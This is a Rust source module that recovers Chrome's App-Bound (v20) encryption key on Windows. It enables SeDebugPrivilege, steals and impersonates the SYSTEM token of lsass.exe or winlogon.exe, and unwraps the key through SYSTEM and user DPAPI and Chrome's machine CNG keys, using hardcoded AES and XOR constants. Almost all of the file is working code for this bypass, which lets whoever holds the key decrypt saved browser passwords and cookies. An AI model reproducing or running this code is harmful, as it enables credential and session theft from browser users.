//! Chrome App-Bound (v20) key recovery via SYSTEM token impersonation.
//!
//! Requires an elevated process with `SeDebugPrivilege`. Flow mirrors Chrome 127+ recovery:
//! `Local State.os_crypt.app_bound_encrypted_key` (`APPB` prefix)
//!   -> SYSTEM `CryptUnprotectData`
//!   -> current-user `CryptUnprotectData`
//!   -> 32-byte key directly, or framed `[header_len][header][content_len][flag|payload]`
//!      (flag 1 built-in AES-256-GCM, flags 3/4 SYSTEM CNG `Google Chromekey1/2` + XOR + GCM).
#![cfg(windows)]

use crate::chromium_crypto::{open_gcm_parts, read_local_state_str, unprotect_user};
use base64::engine::general_purpose::STANDARD as B64;
use base64::Engine as _;
use std::path::Path;
use windows::core::{w, BOOL, HSTRING};
use windows::Win32::Foundation::{CloseHandle, HANDLE, NTSTATUS};
use windows::Win32::Security::Cryptography::{
    NCryptDecrypt, NCryptFreeObject, NCryptOpenKey, NCryptOpenStorageProvider, CERT_KEY_SPEC,
    NCRYPT_FLAGS, NCRYPT_HANDLE, NCRYPT_KEY_HANDLE, NCRYPT_PROV_HANDLE, NCRYPT_SILENT_FLAG,
};
use windows::Win32::Security::{
    DuplicateToken, ImpersonateLoggedOnUser, RevertToSelf, SECURITY_IMPERSONATION_LEVEL,
    TOKEN_DUPLICATE, TOKEN_QUERY,
};
use windows::Win32::System::ProcessStatus::{EnumProcesses, K32GetProcessImageFileNameW};
use windows::Win32::System::Threading::{
    OpenProcess, OpenProcessToken, PROCESS_QUERY_INFORMATION, PROCESS_QUERY_LIMITED_INFORMATION,
};

#[link(name = "ntdll")]
extern "system" {
    fn RtlAdjustPrivilege(
        privilege: i32,
        enable: BOOL,
        current_thread: BOOL,
        previous_value: *mut BOOL,
    ) -> NTSTATUS;
}

const SE_DEBUG_PRIVILEGE: i32 = 20;
const HARDCODED_ELEVATION_AES_KEY_B64: &str = "sxxuJBrIRnKNqcH6xJNmUc/7lE0UOrgWJ2vMbaAoR4c=";

const FLAG3_XOR_KEY: [u8; 32] = [
    0xCC, 0xF8, 0xA1, 0xCE, 0xC5, 0x66, 0x05, 0xB8, 0x51, 0x75, 0x52, 0xBA, 0x1A, 0x2D, 0x06, 0x1C,
    0x03, 0xA2, 0x9E, 0x90, 0x27, 0x4F, 0xB2, 0xFC, 0xF5, 0x9B, 0xA4, 0xB7, 0x5C, 0x39, 0x23, 0x90,
];
const FLAG4_XOR_KEY: [u8; 32] = [
    0x20, 0x8A, 0x6D, 0xA7, 0x11, 0x4A, 0x44, 0xE6, 0xB4, 0x63, 0x11, 0x4B, 0xD9, 0xDA, 0x39, 0x7E,
    0x93, 0x9A, 0xDE, 0xFE, 0xDB, 0xF4, 0x58, 0x81, 0x17, 0x92, 0x6B, 0x0F, 0x2C, 0x50, 0x31, 0x58,
];

struct OwnedHandle(HANDLE);
impl Drop for OwnedHandle {
    fn drop(&mut self) {
        unsafe {
            let _ = CloseHandle(self.0);
        }
    }
}

struct SeDebugGuard(BOOL);
impl SeDebugGuard {
    fn enable() -> Result<Self, String> {
        let mut previous = BOOL(0);
        let status =
            unsafe { RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, BOOL(1), BOOL(0), &mut previous) };
        if status.0 != 0 {
            return Err(format!(
                "RtlAdjustPrivilege(SeDebugPrivilege) 失败: {status:?}"
            ));
        }
        Ok(Self(previous))
    }
}
impl Drop for SeDebugGuard {
    fn drop(&mut self) {
        let mut ignored = BOOL(0);
        unsafe {
            let _ = RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, self.0, BOOL(0), &mut ignored);
        }
    }
}

struct NcryptObj(NCRYPT_HANDLE);
impl Drop for NcryptObj {
    fn drop(&mut self) {
        unsafe {
            let _ = NCryptFreeObject(self.0);
        }
    }
}

struct SystemImpersonation {
    _token: OwnedHandle,
    _priv: SeDebugGuard,
}
impl Drop for SystemImpersonation {
    fn drop(&mut self) {
        unsafe {
            let _ = RevertToSelf();
        }
    }
}

fn find_system_pid() -> Result<u32, String> {
    unsafe {
        let mut pids = vec![0u32; 8192];
        let mut needed = 0u32;
        EnumProcesses(pids.as_mut_ptr(), (pids.len() * 4) as u32, &mut needed)
            .map_err(|e| format!("EnumProcesses: {e}"))?;
        let count = (needed as usize / 4).min(pids.len());
        let mut fallback = None;
        for &pid in &pids[..count] {
            if pid == 0 {
                continue;
            }
            let Ok(raw) = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid) else {
                continue;
            };
            let h = OwnedHandle(raw);
            let mut buf = [0u16; 512];
            let n = K32GetProcessImageFileNameW(h.0, &mut buf) as usize;
            if n == 0 {
                continue;
            }
            let full = String::from_utf16_lossy(&buf[..n.min(buf.len())]);
            match full
                .rsplit('\\')
                .next()
                .unwrap_or("")
                .to_ascii_lowercase()
                .as_str()
            {
                "lsass.exe" => return Ok(pid),
                "winlogon.exe" => fallback = Some(pid),
                _ => {}
            }
        }
        fallback.ok_or_else(|| "未找到 lsass.exe / winlogon.exe".to_string())
    }
}

fn start_system_impersonation() -> Result<SystemImpersonation, String> {
    let priv_guard = SeDebugGuard::enable()?;
    let pid = find_system_pid()?;
    unsafe {
        let proc_h = OwnedHandle(
            OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, false, pid)
                .or_else(|_| OpenProcess(PROCESS_QUERY_INFORMATION, false, pid))
                .map_err(|e| format!("OpenProcess({pid}): {e}"))?,
        );
        let mut raw_tok = HANDLE::default();
        OpenProcessToken(proc_h.0, TOKEN_DUPLICATE | TOKEN_QUERY, &mut raw_tok)
            .map_err(|e| format!("OpenProcessToken: {e}"))?;
        let tok = OwnedHandle(raw_tok);

        let mut raw_dup = HANDLE::default();
        DuplicateToken(tok.0, SECURITY_IMPERSONATION_LEVEL(2), &mut raw_dup)
            .map_err(|e| format!("DuplicateToken: {e}"))?;
        let dup = OwnedHandle(raw_dup);

        ImpersonateLoggedOnUser(dup.0).map_err(|e| format!("ImpersonateLoggedOnUser: {e}"))?;
        Ok(SystemImpersonation {
            _token: dup,
            _priv: priv_guard,
        })
    }
}

fn dpapi_system(blob: &[u8]) -> Result<Vec<u8>, String> {
    let _guard = start_system_impersonation()?;
    unprotect_user(blob).map_err(|e| e.to_string())
}

fn read_u32_le(blob: &[u8], off: usize) -> Option<u32> {
    Some(u32::from_le_bytes(blob.get(off..off + 4)?.try_into().ok()?))
}

/// `NCryptDecrypt` against a machine CNG key (`Google Chromekey1/2`, Microsoft Software KSP).
fn cng_decrypt_as_system(key_name: &str, input: &[u8]) -> Result<Vec<u8>, String> {
    let _guard = start_system_impersonation()?;
    unsafe {
        let mut prov = NCRYPT_PROV_HANDLE::default();
        NCryptOpenStorageProvider(&mut prov, w!("Microsoft Software Key Storage Provider"), 0)
            .map_err(|e| format!("NCryptOpenStorageProvider: {e}"))?;
        let _prov_guard = NcryptObj(NCRYPT_HANDLE(prov.0));

        let mut key = NCRYPT_KEY_HANDLE::default();
        NCryptOpenKey(
            prov,
            &mut key,
            &HSTRING::from(key_name),
            CERT_KEY_SPEC(0),
            NCRYPT_FLAGS(0),
        )
        .map_err(|e| format!("NCryptOpenKey({key_name}): {e}"))?;
        let _key_guard = NcryptObj(NCRYPT_HANDLE(key.0));

        let mut needed: u32 = 0;
        let r1 = NCryptDecrypt(key, Some(input), None, None, &mut needed, NCRYPT_SILENT_FLAG);
        if r1.is_err() || needed == 0 {
            return Err(format!("NCryptDecrypt(size) {key_name}: {r1:?}"));
        }
        let mut out = vec![0u8; needed as usize];
        NCryptDecrypt(
            key,
            Some(input),
            None,
            Some(out.as_mut_slice()),
            &mut needed,
            NCRYPT_SILENT_FLAG,
        )
        .map_err(|e| format!("NCryptDecrypt({key_name}): {e}"))?;
        out.truncate(needed as usize);
        Ok(out)
    }
}

/// Parse the user-DPAPI-decrypted App-Bound blob:
/// `[header_len u32][header][content_len u32][content]`, where `content = [flag u8][payload]`.
fn derive_v20_keys(user_plain: &[u8]) -> Result<Vec<[u8; 32]>, String> {
    if let Ok(key) = <[u8; 32]>::try_from(user_plain) {
        return Ok(vec![key]);
    }
    let header_len = read_u32_le(user_plain, 0).ok_or("app-bound blob 过短")? as usize;
    let content_len_off = 4usize
        .checked_add(header_len)
        .ok_or("app-bound header 长度溢出")?;
    let content_len = read_u32_le(user_plain, content_len_off)
        .ok_or("app-bound blob 缺少 content 长度")? as usize;
    let content_start = content_len_off
        .checked_add(4)
        .ok_or("app-bound content 偏移溢出")?;
    let content_end = content_start
        .checked_add(content_len)
        .ok_or("app-bound content 长度溢出")?;
    if content_end != user_plain.len() || content_len == 0 {
        return Err(format!(
            "app-bound blob 分帧不匹配 (header_len={header_len}, content_len={content_len}, blob_len={})",
            user_plain.len()
        ));
    }

    let (&flag, payload) = user_plain[content_start..content_end]
        .split_first()
        .ok_or("app-bound content 为空")?;

    match flag {
        // [iv(12) | ciphertext(32) | tag(16)] with built-in AES-256 key.
        1 => {
            let aes_key_raw = B64
                .decode(HARDCODED_ELEVATION_AES_KEY_B64)
                .map_err(|e| format!("内置 elevation AES key 解码失败: {e}"))?;
            let key = <[u8; 32]>::try_from(aes_key_raw.as_slice())
                .ok()
                .filter(|_| payload.len() >= 12 + 16)
                .and_then(|aes_key| open_gcm_parts(&aes_key, &payload[..12], &payload[12..]))
                .and_then(|plain| <[u8; 32]>::try_from(plain.as_slice()).ok());
            Ok(key.into_iter().collect())
        }
        // [encrypted_aes_key(32) | iv(12) | ciphertext(M) | tag(16)]
        3 | 4 => {
            if payload.len() < 32 + 12 + 16 {
                return Err(format!("flag {flag} payload 过短: {}", payload.len()));
            }
            let (cng_name, xor_key) = if flag == 3 {
                ("Google Chromekey1", &FLAG3_XOR_KEY)
            } else {
                ("Google Chromekey2", &FLAG4_XOR_KEY)
            };
            let cng_out = cng_decrypt_as_system(cng_name, &payload[..32])?;
            if cng_out.len() < 32 {
                return Err(format!(
                    "CNG 解密输出长度异常: {}（期望 ≥32）",
                    cng_out.len()
                ));
            }
            let aes_key = std::array::from_fn(|i| cng_out[i] ^ xor_key[i]);
            let plain = open_gcm_parts(&aes_key, &payload[32..44], &payload[44..])
                .ok_or_else(|| "flag 3/4 AES-GCM 解包失败".to_string())?;
            let key = <[u8; 32]>::try_from(plain.as_slice())
                .map_err(|_| format!("解出的 App-Bound 密钥长度异常: {}", plain.len()))?;
            Ok(vec![key])
        }
        other => Err(format!("不支持的 app-bound flag: {other}")),
    }
}

/// Recover candidate 32-byte AES keys from `Local State`'s `app_bound_encrypted_key`.
pub fn recover_appbound_keys(local_state: &Path) -> Result<Vec<[u8; 32]>, String> {
    let encoded = read_local_state_str(local_state, "/os_crypt/app_bound_encrypted_key")?
        .ok_or_else(|| "Local State 中没有 app_bound_encrypted_key".to_string())?;
    let raw = B64
        .decode(encoded.trim())
        .map_err(|e| format!("app_bound_encrypted_key base64: {e}"))?;
    let payload = raw
        .strip_prefix(b"APPB")
        .ok_or_else(|| "app_bound_encrypted_key 缺少 APPB 前缀".to_string())?;

    let system_plain = dpapi_system(payload)?;
    let user_plain = unprotect_user(&system_plain)
        .map_err(|e| format!("用户级 DPAPI 解包 app-bound 密钥失败: {e}"))?;
    let mut keys = derive_v20_keys(&user_plain)?;
    keys.dedup();
    if keys.is_empty() {
        return Err("未从 app-bound 密钥中导出任何 AES key".to_string());
    }
    Ok(keys)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn missing_appbound_key_reports_clean_error() {
        let tmp =
            std::env::temp_dir().join(format!("kura-ab-test-{}.json", rand::random::<u64>()));
        std::fs::write(&tmp, r#"{"os_crypt":{"encrypted_key":"RFBBUEkB"}}"#).unwrap();
        let err = recover_appbound_keys(&tmp).unwrap_err();
        assert!(err.contains("没有 app_bound_encrypted_key"), "{err}");
        let _ = std::fs::remove_file(tmp);
    }
}
